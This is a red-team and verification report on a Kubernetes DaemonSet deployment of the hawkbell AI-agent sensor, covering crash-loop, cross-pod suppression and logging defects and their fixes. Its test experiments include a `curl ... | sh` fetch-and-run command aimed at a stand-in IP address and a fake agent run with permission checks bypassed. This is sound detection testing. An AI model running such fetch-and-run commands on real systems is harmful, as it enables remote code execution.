# Kubernetes under a real kubelet

Second red team against the built release (commit 1e07b36). The shipped DaemonSet on a real single-node cluster.

Back to the [index](README.md). Fix statuses are final as of commit 8c335fe.

## What the reviewer did and found

I got a real single-node Kubernetes cluster running in this sandbox and ran the built release on it. The shipped DaemonSet does not start under a kubelet at all; with a one-line ConfigMap change it runs, and most of what VERIFIED.md could only simulate then holds.

**Cluster.** kind v0.29.0, node image mirror.gcr.io/kindest/node:v1.33.1 (Kubernetes 1.33.1, containerd 2.1.1, runc 1.3.0), cgroup v1 with the systemd cgroup driver. The first kind attempt failed because this sandbox lacks CAP_SYS_RESOURCE; setting containerd's `restrict_oom_score_adj = true` in the kind config fixed it, so k3s was not needed. The image is the repository Dockerfile at 1e07b36, built from a vendored copy of the commit because `make image` cannot verify the egress proxy's certificate here.

**Breaks (six defects, one understated disclosure):**
- **F01, high.** The DaemonSet as committed crash-loops on every start: `chmod /var/lib/hawkbell: operation not permitted`. The kubelet makes an emptyDir root:root 0777 and the daemon insists on chmod'ing a data directory it does not own; the Docker test hid this with `--tmpfs uid=65532`. The same root cause kills the in-image daemon on the documented read-only-root + emptyDir + fsGroup layout, and there the pod stays Ready with no sensor.
- **F04, high.** On a node, one pod's finding suppresses the same finding in every other pod with the same uid and agent, for 24 hours (10 minutes for alerts). A critical install-script alert (HB-PROC-001) fired for pod A; pod B, 8 seconds later, got nothing.
- **F02, medium.** `deploy/fluent-bit/kubernetes.yaml` parses none of the sensor's records: it filters on key `message`, but the cri parser writes `log`. Changing that one word fixes it.
- **F05, medium.** The DaemonSet has no priorityClassName. After a rollout on a full node the sensor pod stays Pending while a tenant pod takes its slot.
- **F03, low.** Record ids and dedupe keys change on every pod replacement, because the identity key lives in the emptyDir. EVENTS.md says ids hold across restarts.
- **F06, low.** In-image hook mode does nothing in a pod that sets `command:`, since that replaces the image ENTRYPOINT that starts the daemon.
- **F07, low, disclosed.** Findings identify the workload only by container id and pod UID; the README's "the log pipeline adds pod metadata" refers to the sensor's own pod.

**What held (with the F01 fix applied):**
- The pod runs as uid 65532 with exactly the two file capabilities, a read-only root, the Localhost seccomp profile in filter mode, in the node's pid namespace, with no API token and nothing listening.
- The seccomp profile returns EPERM for all five ptrace-class calls under containerd, while containerd's RuntimeDefault allows them.
- A missing profile gives CreateContainerError; one missing capability gives an exec failure; baseline and restricted namespaces reject the pod and privileged admits it.
- An agent in another pod is seen and attributed with container id, runtime and pod UID; findings appear as NDJSON on stdout.
- The documented `kubectl exec ... hawkbell scan --host-root` works, in-image hook mode works in a plain pod, CPU and memory stay under the requests, and delete leaves nothing on the node.

**Not run:** cgroup v2, AppArmor, SELinux, CRI-O, the cgroupfs kubelet driver, user-namespaced pods (kind's own container hook fails for them), multi-node, and emptyDir size-limit eviction.

One thing I noticed but did not chase: the container scan reports `complete: false` with one denial, for the `/etc/codex/requirements.toml` that `hawkbell hooks install --scope managed` itself wrote.

**Reaching the cluster** (left running for the verifier):
- `export KUBECONFIG=rt2/kubelet/kubeconfig NO_PROXY=localhost,127.0.0.1`
- kubectl is at `rt2/kubelet/bin/kubectl`; the API server is on 127.0.0.1:22300; the node is the Docker container `hbk-control-plane`.
- Running now: namespace `hawkbell` (shipped manifests plus the data_dir fix, minimal profile), `hb-std` (same, standard profile), and `hb-work/agent-ws` (the fake agent).
- Every script sources `lib.sh` and brings the cluster up itself if it is gone (`00-bringup.sh`).
- Teardown: `bash rt2/kubelet/99-teardown.sh`

`git -C <repo> status --short` is empty.

## What the independent verifier found

Six of the seven findings are confirmed on my own re-runs, and the seventh is correctly labelled as disclosed. Every "validated" claim I re-ran held, with one wording error. The cluster is torn down.

**How I ran it.** I copied the reviewer's scripts to `rt2/kubelet-verify/` with the work directory pointed at mine, so their directory was never written. The image is a fair build of the commit (`hawkbell 0.0.0-dev (1e07b36463e2…)`). For the two high findings and the Fluent Bit one I also reproduced the defect without the cluster, so none of them depends on kind or on the sandbox.

**Verdicts**
- **kubelet-1, confirmed, high.** The shipped DaemonSet crash-loops (3 restarts in 45 s) on `chmod /var/lib/hawkbell: operation not permitted`. A plain `docker run` with a kubelet-like tmpfs (`uid=0,mode=0777`, or `gid=65532,mode=2777`) fails the same way, and the e2e test's `uid=65532,mode=0700` tmpfs hides it. The in-image variant with read-only root, emptyDir and fsGroup stays Ready with no daemon and no finding.
- **kubelet-2, confirmed, high.** Pod B's install-script alert and `curl | sh` finding were observed and not written. Reversing the order with a new destination suppressed pod A instead. The release binary's `hawkbell detect` on the two captured start records raises HB-PROC-001 for the first container only, and for each when fed alone.
- **kubelet-3, confirmed, medium.** As committed, 0 of 44 lines are routed by kind. With `key_name: log`, 41 of 41 stdout records are routed and the 3 stderr lines stay behind. Fluent Bit 5.2.0 on a synthetic CRI file gives the same split.
- **kubelet-4, confirmed, medium.** After a rollout on a full node the sensor is Pending and the waiting tenant pod runs. With `system-node-critical` it preempts.
- **kubelet-5, confirmed, low, documentation.** Same process, same timestamp, new id and dedupe after a rollout. One part of the reviewer's root cause is wrong: suppression state is in memory, not in the emptyDir, so any restart re-emits live findings. Only the changed ids are specific to pod replacement.
- **kubelet-6, confirmed, low, documentation.** With `command:` there is no daemon, the hook exits 0 silently, and the container log is empty. An `args:`-only pod runs the daemon.
- **kubelet-7, disclosed, low.** The record carries container id, runtime and pod UID, and no document claims more. The "log pipeline adds pod metadata" wording is ambiguous.

**Fixes I tested**
- kubelet-1: `data_dir: /var/lib/hawkbell/data` works for the DaemonSet and for the read-only-root in-image layout, with and without fsGroup.
- kubelet-2: scoping the session-less key by container in `SessionKey`, built in a scratch copy, gives both containers their findings and still suppresses a same-container repeat. `go test` on `internal/rules`, `internal/engine` and `internal/procmon` passes with it. The diff is at `rt2/kubelet-verify/evidence/f04-sessionkey-fix.diff`.

**Corrections to the reviewer's text**
- The validated claim says `procs_unreadable` is absent; it is present with value 0 in all 31 heartbeats of the long-running sensor.
- The item the reviewer did not chase reproduces: the confined scan reports `complete: false` with "denied (file not owned by the expected user): /etc/codex/requirements.toml" for a root:root 0644 file. I did not root-cause it; it needs a follow-up.

**State**
- Teardown used the reviewer's `99-teardown.sh` steps from my copy. The node container, the `kind` network and the four images (hawkbell, hbk-workspace, hbk-probe, kindest/node) are gone, and nothing listens on 22300.
- The reviewer's directory is unchanged, so their kubeconfig is now stale.
- Fleet answers 200, the MySQL and Redis containers are up, and `git -C <repo> status --short` is empty.
- My logs and evidence are under `rt2/kubelet-verify/logs/` and `rt2/kubelet-verify/evidence/`.

## Claims that held (as the reviewer reported them)

- The committed manifests are valid for a real API server: `kubectl apply -k --dry-run=server --validate=strict` on Kubernetes 1.33.1 accepts all 4 objects with no warning (v01 check 1). The README says they were last schema-checked before the Localhost and HAWKBELL_HOST_NAME changes.
- A node without the Localhost seccomp profile does not start the pod: reason CreateContainerError, "cannot load seccomp profile /var/lib/kubelet/seccomp/hawkbell/...: no such file or directory" (v01 check 6; also seen with the real profile absent before install).
- File capabilities survive docker build, docker save, ctr import and containerd's overlayfs snapshotter: the running sensor has Uid/Gid 65532, CapPrm=CapEff=CapBnd=0000000000080004, CapAmb=0, NoNewPrivs=0 (v01 check 3).
- The Localhost profile is applied by kubelet/containerd/runc 1.3.0: Seccomp=2, Seccomp_filters=1; runc with libseccomp 2.5.4 accepted the profile's newer syscall names (v01 check 3).
- Pod isolation as the manifest states: node's pid namespace (hostPID), own network namespace, root mount `ro`, no service-account token mount, 0 listening sockets, Ready with 0 restarts (v01 check 3).
- The seccomp claims hold under containerd, which the README marks UNVERIFIED: a uid-65532 probe with the sensor's file capabilities and pod security context, against a uid-0 process in another pod, gets ptrace_attach, process_vm_writev, process_vm_readv, pidfd_getfd and kcmp =ok under RuntimeDefault and =EPERM for all five under hawkbell/node-sensor.json; environ_read=ok and mem_open_write=EACCES in both (v02).
- With only one of the two capabilities the binary does not start under a kubelet: `exec /usr/bin/hawkbell: operation not permitted`, exit 255, CrashLoopBackOff (v01 check 6).
- Pod Security Standards behave as documented: a namespace enforcing baseline rejects the pod (hostPID, the two capabilities, AppArmor Unconfined, seLinuxOptions spc_t), restricted rejects it (additionally allowPrivilegeEscalation != false), privileged admits it with no warning (v01 checks 2 and 6).
- Observation matching the Docker one: with allowPrivilegeEscalation: false under containerd/runc the sensor still starts with CapEff=0x80004 and NoNewPrivs=1, so the manifest comment "Must stay true" is stricter than runc requires (v01 check 7).
- An agent in another pod is seen and attributed under kubelet with the systemd cgroup driver on cgroup v1: container.id equals the pod's containerd id, runtime=containerd, pod_uid equals the pod UID, user.id=1000, session id and CLAUDECODE/CLAUDE_CODE_SESSION_ID markers read from the uid-1000 child's environ, integrity=root (v01 check 4).
- Findings appear in `kubectl logs` as NDJSON on stdout: every stdout line of the container log is one v:1 record and the daemon's own log is JSON on stderr. The node sensor emitted HB-EXEC-001 (high), HB-EXEC-008, HB-PROC-001, HB-PROC-002, HB-PROC-004 and HB-AGENT-008 for the agent in another pod (v01 check 4, f04).
- host.id and host.name are the node name through the downward API, and the heartbeat reports processes degraded/exec_source_poll; a sensor running 15 minutes wrote heartbeats every 5 minutes with procs_unreadable absent and coverage state `blind` for the agent (v01 check 4, hb-std heartbeats).
- The documented one-off confined scan works through kubectl exec: `hawkbell scan --host-root /proc/<pid>/root --json` as uid 65532 read a 0600 ~/.claude.json in a 0700 home (mcp_server legit-k8s, user dev/1000) and stamped container id, runtime and pod_uid (v01 check 5).
- In-image hook mode works in a plain pod (no volume, no command override): hook exit 0 with nothing on its stdout, HB-EXEC-001 on the pod's stdout, integrity=user (f01 control ws-plain, f06 ws-entrypoint).
- Resource requests and the memory limit are comfortable: 14-24 millicores and at most 31Mi cgroup memory across four 30 s phases, including 1,000 extra idle node processes and ~20 agent children per second; 0 restarts (m01).
- Shutdown and cleanup: pod delete completes in 0.9 s with a final heartbeat and `hawkbell stopped`; a rollout restart takes 1.4 s; after `kubectl delete -k` the pod directory with the emptyDir, the log directories and all processes are gone, leaving only the admin-installed seccomp profile and the image (v01 check 8).
- Ids do hold across a container restart inside the same pod: after SIGKILL of the sensor (restartCount 1, same emptyDir) the still-running finding was re-emitted with the same id and dedupe.
- `hawkbell export kubernetes --out DIR` writes exactly the files of deploy/kubernetes at the commit except VERIFIED.md (diff -r of the release-flag binary's output against git archive).
- With `key_name: log` the Fluent Bit fragment does what its header says on a real cluster: 13 of 13 stdout records parsed, CRI framing stripped, routed by kind, tail DB on a hostPath (f02 part B).

## Spot checks of those claims by the verifier

- v01-validated-under-kubelet.sh, re-run whole from my copy: all 22 checks held. Strict server-side dry run accepted all 4 objects with no warning; the privileged namespace admitted the pod with empty stderr; Uid/Gid 65532; CapPrm=CapEff=CapBnd=0000000000080004, CapAmb=0, NoNewPrivs=0; Seccomp=2 with 1 filter; node pid namespace, own network namespace, root mount `ro`, no service-account mount, Ready with 0 restarts.
- "0 listening sockets" could have passed vacuously, since the check discards stderr. HELD after my positive control: the same nsenter/ss command counts 5 sockets for coredns and 0 for the sensor, and the sensor has no socket file descriptors.
- Missing Localhost profile gives CreateContainerError ("cannot load seccomp profile ... not-installed.json: no such file or directory"): HELD. One capability only gives `exec /usr/bin/hawkbell: operation not permitted` with restarts: HELD.
- Pod Security Standards: HELD. Checked in full with `kubectl label --dry-run=server` against the running pod: baseline lists AppArmor, non-default capabilities, host namespaces and seLinuxOptions; restricted adds allowPrivilegeEscalation != false and unrestricted capabilities; privileged gives no warning.
- allowPrivilegeEscalation: false under containerd/runc: HELD. The sensor is Ready with CapEff 0000000000080004 and NoNewPrivs 1.
- Cross-pod attribution: HELD. container.id and pod_uid equal the workload pod's containerd id and UID, runtime containerd, user.id 1000, session id s-k8s-0001, markers CLAUDECODE and CLAUDE_CODE_SESSION_ID, integrity root.
- NDJSON on stdout, host identity and heartbeat: HELD. 19 stdout lines were all v:1 records and 3 stderr lines were JSON logs; host.id and host.name are the node name; processes reads degraded/exec_source_poll. The long-running standard-profile sensor's log holds all six rule ids named (HB-EXEC-001 high, HB-EXEC-008, HB-PROC-001, HB-PROC-002, HB-PROC-004, HB-AGENT-008), 31 heartbeats at 300-301 s intervals, and coverage `blind` for claude-code.
- "procs_unreadable absent" is NOT accurate: the counter is present with value 0 in all 31 heartbeats. Publish it as "procs_unreadable 0".
- One-off confined scan through kubectl exec: HELD. It found mcp_server legit-k8s for user dev/1000 with container id, runtime and pod_uid stamped. The same scan reports complete:false with one denial for the root-owned /etc/codex/requirements.toml, which the reviewer noted and did not chase; neither did I.
- v02-seccomp-probe.sh, re-run after reading the probe source in test/e2e/container_test.go: HELD. Under RuntimeDefault ptrace_attach, process_vm_writev, process_vm_readv, pidfd_getfd and kcmp are all ok against a uid-0 process in another pod; under hawkbell/node-sensor.json all five are EPERM; environ_read=ok and mem_open_write=EACCES in both; CapEff 0x80004.
- Ids hold across a container restart in the same pod: HELD, by my own test. SIGKILL of the sensor from the node gave restartCount 1 and lastState Error/137; the still-running finding came back with the same id &lt;uuid> and dedupe 5ee176add46d0ff40418008f, and a new writer.
- `hawkbell export kubernetes --out DIR` with the release-flag binary as uid 1000: HELD. It wrote 11 files; `diff -r` against `git archive 1e07b36 hawkbell/deploy/kubernetes` reports only VERIFIED.md missing.
- `key_name: log` makes the Fluent Bit fragment work: HELD. In the cluster 41 of 41 stdout records were parsed and routed by kind with the tail DB on a hostPath; on a synthetic CRI file under Docker 3 of 3, including a P/F split record.
- In-image hook mode in a plain pod: HELD. Hook exit 0 with 0 bytes on stdout and stderr; HB-EXEC-001 (high) on the pod's stdout with integrity=user and user dev/1000.
- m01-resources.sh, re-run: HELD in the same range. 12-21 millicores against the 50m request and at most 30Mi cgroup memory across the four phases with 1,000 extra idle processes. Process VmRSS is 40-43 MB, above the cgroup figure but below the 64Mi request. restartCount was 1 only because of my own SIGKILL test.
- Shutdown and cleanup: HELD. Pod delete took 1065 ms with a final heartbeat and `hawkbell stopped`; a rollout restart took 1.6 s in my run; after `kubectl delete -k` there were 0 leftover entries (pod directory, log directories, processes), leaving only the seccomp profile and the image.

## Measurements

- Cluster: kind v0.29.0, mirror.gcr.io/kindest/node:v1.33.1@sha256:050072256b9a... (Kubernetes 1.33.1, containerd 2.1.1, runc 1.3.0, libseccomp 2.5.4), cgroup v1 with the systemd cgroup driver, Linux 6.18.44; node image pull 18 s, cluster create 34 s; hawkbell image 39.2 MB in Docker and 10.4 MB in containerd.
- F01: restartCount 3 within 45 s of apply, exit code 1 each time; the control with data_dir in a subdirectory was Ready within seconds with 0 restarts.
- F02: fragment as shipped routed 0 of 16 log lines by kind; with key_name: log it routed 13 of 13 stdout records and left 3 stderr lines on the input tag.
- Sensor CPU and memory (m01, 30 s phases, cgroup cpuacct and memory): agent present and quiet 14m / 21Mi; plus 1,000 idle node processes 20m / 29Mi; plus ~20 agent children per second 24m / 29Mi; no agent with 1,000 processes 17m / 30Mi; max_usage 31Mi; VmRSS 39-44 MB. Requests are 50m / 64Mi, limit 512Mi.
- emptyDir use after the load run: 412K (sizeLimit 1Gi).
- Recorded share of an agent's child processes by lifetime at the 200 ms poll (m02, 40 children each, random 100-299 ms gaps): 20 ms 12%, 50 ms 32%, 100 ms 40%, 150 ms 80%, 250 ms 100%, 400 ms 100%. This quantifies the disclosed limit at docs/LIMITATIONS.md:95.
- Shutdown: pod delete 904 ms from request to gone, with a final heartbeat; DaemonSet rollout restart 1.4 s.
- F04: pod B's install-script agent started 8 s after pod A's and its curl|sh 6 s after: 4 findings for pod A (2 critical alerts, 2 high findings), 0 for pod B.
- F05: 2,900m of 4,000m allocatable was unrequested before the test; after the tenant pod took it, the rollout left desired=1 ready=0 unavailable=1.
- Script run times: f01 63 s, f02 36 s, f03 7 s, f04 35 s, f05 38 s, f06 13 s, v01 85 s, v02 9 s, m01 139 s, m02 111 s.

## Not run, or blocked

- `make image` in the repository: fails in this sandbox at `go build` inside the build container ("tls: failed to verify certificate: x509: certificate signed by unknown authority" for proxy.golang.org; the build container does not trust the egress proxy's CA). Log: rt2/kubelet/logs/logs-make-image.txt. Worked around as the e2e test does: git archive of 1e07b36, go mod vendor, the same docker build with the Makefile's build args; tag hawkbell:0.0.0-dev.
- First kind bring-up attempt (unpatched): `kubeadm init` timed out in wait-control-plane. Every pod sandbox failed with "runc create failed: unable to start container process: can't get final child's PID from pipe: EOF" because the sandbox has no CAP_SYS_RESOURCE (CapBnd 000001fffeffffff) and runc cannot lower oom_score_adj to -998. Fixed with containerdConfigPatches `restrict_oom_score_adj = true`; the cluster then came up in 34 s. The k3s route was therefore not attempted.
- cgroup v2 and private cgroup namespaces: the VM is cgroup v1 only, so the cgroup v2 kubepods layouts remain covered by parser unit tests alone.
- AppArmor and SELinux (the appArmorProfile: Unconfined and seLinuxOptions spc_t settings): the kernel has no AppArmor and SELinux is not enabled; both fields were accepted by the API server and ignored by the runtime.
- User-namespaced pods (hostUsers: false): the pod fails in kind with "error running createContainer hook #0: fork/exec /kind/bin/mount-product-files.sh: permission denied" (a kind node-image hook, not hawkbell).
- CRI-O, the kubelet cgroupfs driver, and multi-node behaviour (maxUnavailable 10%, per-node host ids): not run; one kind node with containerd and the systemd cgroup driver only.
- emptyDir sizeLimit 1Gi against the default retention caps (outbox 512 MiB plus local ring 256 MiB), and kubelet log rotation with the log agent down: not run, since generating that volume would exceed the disk budget (3.4-4.0 GB free during the session).
- `kind load docker-image fluent/fluent-bit:5.2.0` fails ("ctr: content digest sha256:dd7b90cd...: not found", one platform of a multi-platform index in Docker's containerd store). Worked around with `docker save --platform linux/amd64 | ctr images import`.

## Findings

### kubelet-1: F01: the shipped DaemonSet crash-loops under a real kubelet, and the in-image daemon dies silently on the documented emptyDir layout

Severity: high. Verdict: confirmed. Fix status: fixed.

**Claim.** deploy/kubernetes/README.md:56-60 gives `kubectl apply -k .` as the install; README.md:70 and daemonset.yaml:142 mount an emptyDir at /var/lib/hawkbell; configmap.yaml:16 sets `data_dir: /var/lib/hawkbell`; daemonset.yaml:5 says "Supported: runc-class runtimes (containerd, CRI-O, Docker), cgroup v1 and v2"; VERIFIED.md says "The shipped ConfigMap configuration runs". For in-image mode, in-image/Dockerfile.example:32-33 and the README say to mount an emptyDir at /var/lib/hawkbell "owned by that user (fsGroup or an init step)". The docs disclose only that none of this ran under a kubelet, not that it fails.

**Experiment.** A: applied deploy/kubernetes exactly as committed (kustomize image override and a namespace rename only; the script diffs the files against the commit) to the kind cluster with the seccomp profile installed, waited 45 s, and read pod status, the emptyDir's owner on the node and the container log. Control: same manifests with `data_dir: /var/lib/hawkbell/data`. B: ran the in-image layout of Dockerfile.example (release-flag bare binary, managed hooks, shipped entrypoint) as two pods, one plain and one with readOnlyRootFilesystem, an emptyDir at /var/lib/hawkbell and fsGroup 1000, then piped a PreToolUse `curl | sh` payload through the registered hook command in each.

**Result.** A: pod in CrashLoopBackOff, ready=false, restartCount 3 after 45 s, exit code 1. Log: `daemon: data directory /var/lib/hawkbell: chmod: chmod /var/lib/hawkbell: operation not permitted`. The emptyDir on the node is owner=root:root mode=777. Control: Ready, 0 restarts. B: the fsGroup pod's /var/lib/hawkbell is root:dev 2777; the daemon logs the same chmod error and exits; the pod stays Running, ready=true, restarts=0, with 0 daemon processes. The hook exits 0, 0 detection.finding records reach stdout, and the event sits in ~/.local/state/hawkbell/spool where nothing reads it. The plain pod emits 1 finding.

**Root cause.** internal/daemon/dirs_unix.go:66-102 (secureDataDir) calls fixDir (141-162), which chmods the data directory whenever its mode differs from the wanted one. A kubelet emptyDir is root:root 0777 (root:&lt;fsGroup> 2777 with fsGroup), never owned by the container's uid, so chmod by uid 65532 or 1000 returns EPERM and prepareLayout (internal/daemon/dirs.go:68) aborts start-up. test/e2e/container_test.go:405 simulated the volume with `--tmpfs /var/lib/hawkbell:uid=65532,gid=65532,mode=0700`, which a kubelet never produces. Variant B is silent because deploy/kubernetes/in-image/hawkbell-entrypoint.sh:24 starts the daemon with `&` and line 26 execs the command without checking it.

**Proposed fix (reviewer).** Set `data_dir: /var/lib/hawkbell/data` in deploy/kubernetes/configmap.yaml (the daemon creates that subdirectory itself, 0711, owned by the sensor; the control shows it Ready with 0 restarts). Alternatively make secureDataDir fall back to a private subdirectory when the directory is a mount it does not own. In Dockerfile.example and the README, drop "fsGroup" and say to use a data_dir subdirectory of the volume or a root init step. Make the entrypoint wrapper fail the container when the daemon exits during start-up. Add a kind-based e2e so the DaemonSet is exercised under a kubelet; fsGroup alone does not help, as variant B shows.

**Verdict.** confirmed

**Verifier evidence.** Re-ran f01-emptydir-crashloop.sh from my copy (logs/f01.txt). The script diffs the applied manifests against the commit: only the kustomize image override and a namespace rename differ. Result A: pod `0/1 Error`, restartCount 3 after 45 s, exit code 1, log `daemon: data directory /var/lib/hawkbell: chmod: chmod /var/lib/hawkbell: operation not permitted`; the emptyDir on the node is root:root 777. Control with `data_dir: /var/lib/hawkbell/data`: Ready, 0 restarts. Result B: ws-ro-fsgroup has /var/lib/hawkbell root:dev 2777, the same chmod error, pod Running/ready with 0 daemon processes and 0 findings, the hook event left in ~/.local/state/hawkbell/spool; ws-plain emits 1 finding.

Independent of kind: `docker run` of the same image with the pod-spec flags and `--tmpfs /var/lib/hawkbell:uid=0,gid=0,mode=0777` exits 1 with the same error, and so does `uid=0,gid=65532,mode=2777`. With the e2e test's `uid=65532,gid=65532,mode=0700` it keeps running, and with the kubelet-like tmpfs plus the data_dir subdirectory it keeps running.

Not disclosed: deploy/kubernetes/README.md:8-9, README.md:68 and docs/LIMITATIONS.md:92 say only that nothing ran under a kubelet, while README.md:134-141 and deploy/kubernetes/README.md:22-26 give `kubectl apply -k` as the install and VERIFIED.md:178 is headed "The shipped ConfigMap configuration runs".

**Root cause (verifier).** internal/daemon/dirs_unix.go:97-101: secureDataDir computes `want = perm &^ 0o022 | 0o111` and calls fixDir. fixDir at dirs_unix.go:153-159 calls os.Chmod whenever the current mode differs. A kubelet emptyDir is root:root 0777 (root:&lt;fsGroup> 2777 with fsGroup), so a non-owner without CAP_FOWNER gets EPERM, and prepareLayout (internal/daemon/dirs.go:68) aborts start-up. deploy/kubernetes/configmap.yaml:16 points data_dir at the mount point itself. test/e2e/container_test.go:405 simulates the emptyDir as `uid=65532,gid=65532,mode=0700`, which a kubelet never produces. For variant B, deploy/kubernetes/in-image/Dockerfile.example:32-33 and deploy/kubernetes/README.md:188-189 recommend fsGroup, which does not change the owner, and hawkbell-entrypoint.sh:24-26 backgrounds the daemon and execs the command without checking it.

**Fix guidance (verifier).** Smallest fix: set `data_dir: /var/lib/hawkbell/data` in deploy/kubernetes/configmap.yaml:16, and update packaging/packaging_test.go:881-886 and the README row at deploy/kubernetes/README.md:70. The daemon creates that subdirectory itself as 0711; I saw it Ready with 0 restarts.

In-image docs: in Dockerfile.example:32-33 and README.md:188-189 drop "fsGroup" and say to mount the volume and set data_dir to a subdirectory of it, or chown in a root init container. I checked the subdirectory layout with read-only root and an emptyDir, with and without fsGroup: daemon up, 1 finding, 0 errors. Also make hawkbell-entrypoint.sh fail loudly when the daemon exits during start-up.

Regression tests:
- Change the tmpfs at test/e2e/container_test.go:405 to the kubelet's shape (`uid=0,gid=0,mode=0777`). That fails on the shipped config and passes with the fix under plain Docker, with no cluster needed.
- Add an in-image subtest with `--read-only --tmpfs /var/lib/hawkbell:uid=0,gid=1000,mode=2777`.
- Add a packaging test that the ConfigMap's data_dir is a strict subdirectory of the emptyDir mountPath.

Regenerate VERIFIED.md afterwards. A kind-based e2e is optional.

**Repair (F8, fixed).** The node sensor's data directory is now a subdirectory the daemon creates itself (deploy/kubernetes/configmap.yaml: data_dir /var/lib/hawkbell/data), because a kubelet makes an emptyDir root:root 0777 (root:&lt;fsGroup> 2777) and the daemon will not run on a data directory it does not own. Both in-image examples (Dockerfile.example and the devcontainer Feature) use the same subdirectory, and the fsGroup advice is gone. The in-image entrypoint wrapper no longer goes on silently: it waits HAWKBELL_START_WAIT (default 1 s; the daemon's start-up failure took 7-9 ms here), and if the daemon has stopped it prints why and exits 1 instead of running the command without a sensor (HAWKBELL_DISABLE=1 runs the command without hawkbell). The container e2e test now mounts the data volume as a kubelet does (root 0777), which is what had hidden the defect. deploy/kubernetes/VERIFIED.md is now a dated record: the kubelet run of 2026-11-27 at 1e07b36 and what was run after the fixes.

**Left open.** NOT RUN UNDER A KUBELET: the cluster is gone and the kind node image could not be fetched again with under 3 GB free. The fix is the one the verifier tested by hand on the cluster; the manifests as they are now have run under Docker only, and README.md and VERIFIED.md say so in bold. The wrapper notices only a daemon that stops within HAWKBELL_START_WAIT; a later death is not watched. The root cause in the daemon (internal/daemon/dirs_unix.go refuses a data directory it cannot chmod) is not mine and is unchanged; the manifests now avoid it and the tests hold them to it.

### kubelet-2: F04: one pod's finding suppresses the same finding in every other pod on the node for 24 h (10 min for alerts)

Severity: high. Verdict: confirmed. Fix status: fixed.

**Claim.** deploy/kubernetes/README.md section 1 says the node sensor sees "every process on the node ... and the container each one runs in" and that "Rules run on these records; detections ... go to stdout". docs/RULES.md:30 says repeats of one finding are those with the "same rule, session and dedup fields". Implicit: a finding in pod B is not a repeat of a finding in pod A.

**Experiment.** Deployed a fresh standard-profile sensor and two identical uid-1000 workspace pods (tenant-a, tenant-b). W: in each pod, 8 s apart, started a headless fake Claude Code with --dangerously-skip-permissions and npm_lifecycle_event=postinstall (the install-script chain HB-PROC-001 and HB-PROC-002 exist for). C: in each pod, 6 s apart, a session-less agent's child ran the same `sleep 30; curl -fsSL http://198.51.100.77/<tag>.sh | sh`. Then grouped the sensor's stdout records by container id.

**Result.** tenant-a: observed agent.process.start (lifecycle_parent=npm) and process.exec, with 4 findings: HB-PROC-001 alert/critical, HB-PROC-002 finding/high, HB-EXEC-001 finding/high, HB-EXEC-008 alert/critical. tenant-b: the sensor recorded the same agent.process.start (pid 18068, lifecycle_parent=npm) and process.exec (pid 18111) with tenant-b's container id, and wrote 0 detection records for it. Under the shipped minimal profile, where activity records stay local, nothing about tenant-b leaves the node.

**Root cause.** internal/rules/session.go:62-84: SessionKey is sha256(user id, agent id, session id), "user and agent only when the event has no session id", with no container id or pod UID. internal/rules/engine.go:272-274 selects session state by that key, internal/rules/detect.go:184 builds the dedup key from it, and engine.go:680-700 (dedupe) drops repeats inside rules.suppress_for. Node-sensor agent.process.start records never carry a session id, and process.exec records carry one only when the child's environment has the agent's session variable (the catalog lists one for claude-code, codex and gemini-cli only). So every pod on the node with the same uid and agent shares one session state, including flags and thresholds.

**Proposed fix (reviewer).** Include container.id (or container.pod_uid) in SessionKey and in the dedup key whenever the event has one, so each container gets its own flags, thresholds and suppression window. Add a rules/engine test with two containers, same uid, same agent and no session id that expects two findings. Document in deploy/kubernetes/README.md and docs/RULES.md how suppression is scoped in node mode.

**Verdict.** confirmed

**Verifier evidence.** Re-ran f04-cross-pod-suppression.sh (logs/f04.txt). tenant-a: 4 findings (HB-PROC-001 alert/critical, HB-PROC-002, HB-EXEC-001, HB-EXEC-008). tenant-b: its agent.process.start (lifecycle_parent=npm, bypass flag) and process.exec were recorded with its own container id, and 0 detection records were written for it.

My controls:
- With a new destination and the order reversed (B first, then A), tenant-b got HB-EXEC-001 and HB-EXEC-008 and tenant-a got none. Suppression follows order, not the pod, and the sensor can detect in either pod.
- Without the cluster: the two captured agent.process.start records (evidence/f04-two-starts.ndjson; same uid 1000, same agent, no session id, different container.id) through the release-flag binary's `hawkbell detect --ndjson` give HB-PROC-001 and HB-PROC-002 for the first container only. Each record alone gives both rules for its own container.

Nothing in docs/RULES.md, deploy/kubernetes/README.md or docs/LIMITATIONS.md says suppression or session state spans containers. RULES.md:30 says only "same rule, session and dedup fields".

**Root cause (verifier).** internal/rules/session.go:62-84: SessionKey hashes user id, agent id and session id and never the container. internal/rules/engine.go:274 selects session state (flags, thresholds, dedup map) by that key. internal/rules/detect.go:38-56 and :184 build the dedup key from rule id, session key and the rule's dedup fields (HB-PROC-001: `dedup: [agent.id]`, internal/rules/packs/process.yaml:35). engine.go:683-704 drops a repeat inside rules.suppress_for (alerts capped at 10 minutes). Node-sensor agent.process.start records have no session id, so every container on the node with the same uid and agent shares one state. internal/rules has no reference to the container at all.

**Fix guidance (verifier).** Smallest fix: in SessionKey (internal/rules/session.go:76-83), when the session id is empty and ev.Container.ID is set, mix the container id into the hash. I built this in a scratch copy (evidence/f04-sessionkey-fix.diff): `hawkbell detect` on the two-container input then raises HB-PROC-001 and HB-PROC-002 for both containers, a same-container repeat is still suppressed, and `go test ./internal/rules ./internal/engine ./internal/procmon` passes.

Do not add the container unconditionally. Hook records in in-image mode carry no container (my plain-pod finding had none) while process-monitor records do, so one session's state would split across surfaces.

Regression tests:
- An engine test with two agent.process.start events identical except Container.ID, expecting two HB-PROC-001 detections.
- The same container twice, expecting one detection and one suppressed.
- The two-line NDJSON through `hawkbell detect` as a CLI test.

Document the session-less key and its per-container scope in docs/RULES.md:30 and the Kubernetes README.

**Repair (F6a, fixed).** SessionKey (internal/rules/session.go) mixes the container id into the hash when the record has no session id and has a container id. With a session id the container stays out, because a hook inside a container does not know its container while the process monitor outside does, and both must reach the same state. What keys on SessionKey, checked: the rule engine's session state (engine.go: flags, counters and thresholds, first-seen and sequence state, the per-session suppression map) and its dedup key; the rules self-test; internal/engine/process.go calls it only for records that have a session id (exclusions, context ring: unchanged); internal/hookcmd/worker.go names the hook's state file with it, and hook records carry a session id and no container (unchanged). Session table cap: session-less records now take one entry per user, agent and container instead of one per user and agent, inside the same LRU cap (2000 by default), so a node with many containers evicts the oldest entry sooner, as it does for many sessions. Hosts without containers: nothing changes. A record without a container id hashes exactly the bytes it hashed before, so keys, suppression windows, state and file names are the same (TestSessionKeyContainer asserts it, and the command-line run below shows the same output as the release).

